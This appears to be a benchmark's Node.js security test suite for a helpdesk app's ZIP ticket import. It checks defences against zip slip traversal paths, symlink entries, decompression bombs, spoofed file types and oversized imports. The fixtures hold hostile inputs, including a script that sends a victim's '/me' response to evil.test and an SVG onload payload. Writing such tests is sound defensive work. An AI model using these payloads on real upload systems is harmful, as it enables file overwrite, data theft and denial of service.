import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, writeFileSync, existsSync, rmSync, realpathSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { withServer, zip, csv, deflateLarge, importInChild, filesUnder, PNG, TXT, refused } from "./helpers.mjs";

const BOMB = 400 * 1024 * 1024;
const MEM_LIMIT_MB = 150;
const sentinelDir = () => realpathSync(mkdtempSync(path.join(tmpdir(), "bench-n2-sentinel-")));
const up = "../".repeat(24);

test("S01_zip_slip_outside_dest", () => withServer(async (s) => {
  const dir = sentinelDir();
  try {
    const rel = dir.replace(/^\/+/, "");
    const names = [
      `${up}${rel}/slip-rel.txt`,
      `files/${up}${rel}/slip-nested.txt`,
      `${dir}/slip-abs.txt`,
      `${up.replace(/\//g, "\\")}${rel.replace(/\//g, "\\")}\\slip-win.txt`,
      `files/./../../${up}${rel}/slip-dot.txt`,
    ];
    const archive = zip([
      { name: "tickets.csv", data: csv([`Logs,carla@client.test,Carla Mendes,,,${names[0]};${names[2]}`, "Other,carla@client.test,Carla Mendes,,,files/ok.txt"]) },
      { name: "files/ok.txt", data: TXT },
      ...names.map((name) => ({ name, data: "pwned\n" })),
    ]);
    const r = await s.importZip("aaron", archive);
    assert.ok(r.status < 500, `import gave ${r.status}`);
    for (const f of ["slip-rel.txt", "slip-nested.txt", "slip-abs.txt", "slip-dot.txt", "slip-win.txt"]) {
      assert.ok(!existsSync(path.join(dir, f)), `archive entry was written outside the import: ${f}`);
    }
    const stray = filesUnder(s.dataDir).filter((f) => /slip-/.test(f) && !f.startsWith(path.join("tenants", "1") + path.sep));
    assert.deepEqual(stray, [], "archive entries written outside the tenant's storage directory");
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}));

test("S02_symlink_entries_not_followed", () => withServer(async (s) => {
  const dir = sentinelDir();
  try {
    const secret = `SENTINEL-${Math.random().toString(36).slice(2)}`;
    writeFileSync(path.join(dir, "secret.txt"), `${secret}\n`);
    const archive = zip([
      { name: "tickets.csv", data: csv(["Notes,carla@client.test,Carla Mendes,,,files/notes.txt", "Shot,carla@client.test,Carla Mendes,,,linkdir/planted.txt"]) },
      { name: "files/notes.txt", data: path.join(dir, "secret.txt"), symlink: true },
      { name: "linkdir", data: dir, symlink: true },
      { name: "linkdir/planted.txt", data: "planted\n" },
    ]);
    const r = await s.importZip("aaron", archive);
    assert.ok(r.status < 500, `import gave ${r.status}`);
    assert.ok(!existsSync(path.join(dir, "planted.txt")), "wrote through a symlinked directory from the archive");
    for (const a of s.allAttachments()) {
      const bytes = await s.download(a.id);
      assert.ok(!bytes.toString("utf8").includes(secret), "an attachment holds the contents of a file the archive linked to");
    }
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}));

test("S03_display_name_sanitized", () => withServer(async (s) => {
  const names = ["files/..\\..\\..\\evil.txt", "files/C:\\Windows\\system.txt", "files/.hidden.txt", "files/bell\u0007\u001b[2Jname.txt"];
  const archive = zip([
    { name: "tickets.csv", data: csv(names.map((n, i) => `T${i},carla@client.test,Carla Mendes,,,"${n}"`)) },
    ...names.map((name) => ({ name, data: TXT })),
  ]);
  const r = await s.importZip("aaron", archive);
  assert.ok(r.status < 500, `import gave ${r.status}`);
  for (const a of s.allAttachments()) {
    assert.ok(!/[\\/]/.test(a.filename), `stored name keeps a path: ${JSON.stringify(a.filename)}`);
    assert.ok(!/[\u0000-\u001f\u007f]/.test(a.filename), `stored name keeps control characters: ${JSON.stringify(a.filename)}`);
    assert.ok(!a.filename.startsWith("."), `stored name is a dotfile: ${JSON.stringify(a.filename)}`);
  }
}));

let bombData;
const bomb = async () => (bombData ??= await deflateLarge("", 0x41, BOMB));

function assertBombHandled(res, label) {
  assert.ok(!res.crashed, `${label}: the server process died (${res.signal ?? ""} ${res.stderr ?? ""})`);
  assert.ok(res.status !== null && refused(res.status), `${label}: gave ${res.status} ${res.body}`);
  assert.ok(res.rssGrowthMb < MEM_LIMIT_MB, `${label}: memory grew by ${res.rssGrowthMb} MB while importing a small archive`);
  assert.equal(res.tickets, 4, `${label}: tickets were imported`);
}

test("S04_bomb_entry_not_inflated", async () => {
  const archive = zip([
    { name: "tickets.csv", data: csv(["Big log,carla@client.test,Carla Mendes,,,logs/huge.txt"]) },
    { name: "logs/huge.txt", raw: await bomb() },
  ]);
  assertBombHandled(importInChild(archive), "400 MB attachment declared in the archive");
});

test("S05_lying_size_capped", async () => {
  const archive = zip([
    { name: "tickets.csv", data: csv(["Big log,carla@client.test,Carla Mendes,,,logs/small.txt"]) },
    { name: "logs/small.txt", raw: await bomb(), size: 2048 },
  ]);
  assertBombHandled(importInChild(archive), "attachment declared as 2 KB that inflates to 400 MB");
});

test("S06_csv_bomb", async () => {
  const head = "subject,requester_email,requester_name,priority,status,attachments\n\"";
  const csvBomb = await deflateLarge(head, 0x41, BOMB);
  for (const [label, entry] of [
    ["tickets.csv that inflates to 400 MB", { name: "tickets.csv", raw: csvBomb }],
    ["tickets.csv declared as 4 KB that inflates to 400 MB", { name: "tickets.csv", raw: csvBomb, size: 4096 }],
  ]) {
    assertBombHandled(importInChild(zip([entry])), label);
  }
});

test("S07_type_from_content", () => withServer(async (s) => {
  const html = "<!doctype html><html><body><script>fetch('/me').then(r=>r.text()).then(t=>location='https://evil.test/?'+t)</script></body></html>";
  const svg = "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(document.domain)\"/>";
  const files = { "files/photo.png": html, "files/scan.jpg": html, "files/report.pdf": svg, "files/anim.gif": html, "files/pic.webp": svg };
  const MAGIC = { "image/png": [0x89, 0x50, 0x4e, 0x47], "image/jpeg": [0xff, 0xd8, 0xff], "image/gif": [0x47, 0x49, 0x46, 0x38],
    "image/webp": [0x52, 0x49, 0x46, 0x46], "application/pdf": [0x25, 0x50, 0x44, 0x46] };
  for (const [name, data] of Object.entries(files)) {
    const archive = zip([
      { name: "tickets.csv", data: csv([`Upload,carla@client.test,Carla Mendes,,,${name}`]) },
      { name, data },
    ]);
    const r = await s.importZip("aaron", archive);
    assert.ok(r.status < 500, `${name}: ${r.status}`);
  }
  for (const a of s.allAttachments()) {
    const bytes = await s.download(a.id);
    const magic = MAGIC[a.content_type];
    if (magic) assert.ok(magic.every((b, i) => bytes[i] === b), `${a.filename} stored as ${a.content_type} but its bytes are not one`);
    assert.ok(!/html|svg|xml|javascript/.test(a.content_type), `${a.filename} stored as ${a.content_type}`);
  }
  // A real PNG is still fine.
  const ok = await s.importZip("aaron", zip([
    { name: "tickets.csv", data: csv(["Real,carla@client.test,Carla Mendes,,,files/real.png"]) },
    { name: "files/real.png", data: PNG },
  ]));
  assert.equal(ok.status, 201, ok.text);
}));

test("S08_failed_import_leaves_no_files", () => withServer(async (s) => {
  const big = Buffer.from("y".repeat(150 * 1024));
  const archive = zip([
    { name: "tickets.csv", data: csv([
      "One,carla@client.test,Carla Mendes,,,files/a.png;files/b.txt",
      "Two,carla@client.test,Carla Mendes,,,files/c.png",
      "Three,carla@client.test,Carla Mendes,,,files/big.txt",
    ]) },
    { name: "files/a.png", data: PNG },
    { name: "files/b.txt", data: TXT },
    { name: "files/c.png", data: PNG },
    { name: "files/big.txt", data: big },
  ]);
  const r = await s.importZip("aaron", archive);
  assert.ok(refused(r.status), `import with a too-large file gave ${r.status}`);
  assert.deepEqual(s.allAttachments(), []);
  assert.deepEqual(filesUnder(s.dataDir), [], "a failed import left files in storage");
  const r2 = await s.importZip("aaron", zip([
    { name: "tickets.csv", data: csv(["One,carla@client.test,Carla Mendes,,,files/a.png", "Two,carla@client.test,Carla Mendes,urgent!,,"]) },
    { name: "files/a.png", data: PNG },
  ]));
  assert.ok(refused(r2.status), `import with a bad priority gave ${r2.status}`);
  assert.deepEqual(filesUnder(s.dataDir), [], "a failed import left files in storage");
}));

test("S09_total_size_bounded", async () => {
  // One ~100 KB file (a few hundred bytes compressed) listed by 2,000 rows: about 200 MB of attachments from a tiny archive.
  const rows = Array.from({ length: 2000 }, (_, i) => `Copy ${i},carla@client.test,Carla Mendes,,,files/a.txt`);
  const archive = zip([
    { name: "tickets.csv", data: csv(rows) },
    { name: "files/a.txt", data: Buffer.alloc(100 * 1024 - 1, 0x41) },
  ]);
  const res = importInChild(archive);
  assert.ok(!res.crashed, `the server process died (${res.signal ?? ""} ${res.stderr ?? ""})`);
  assert.ok(res.status !== null && refused(res.status), `an import writing ~200 MB of attachments from a ${Math.round(archive.length / 1024)} KB archive gave ${res.status}`);
  assert.equal(res.tickets, 4, "tickets were imported");
});
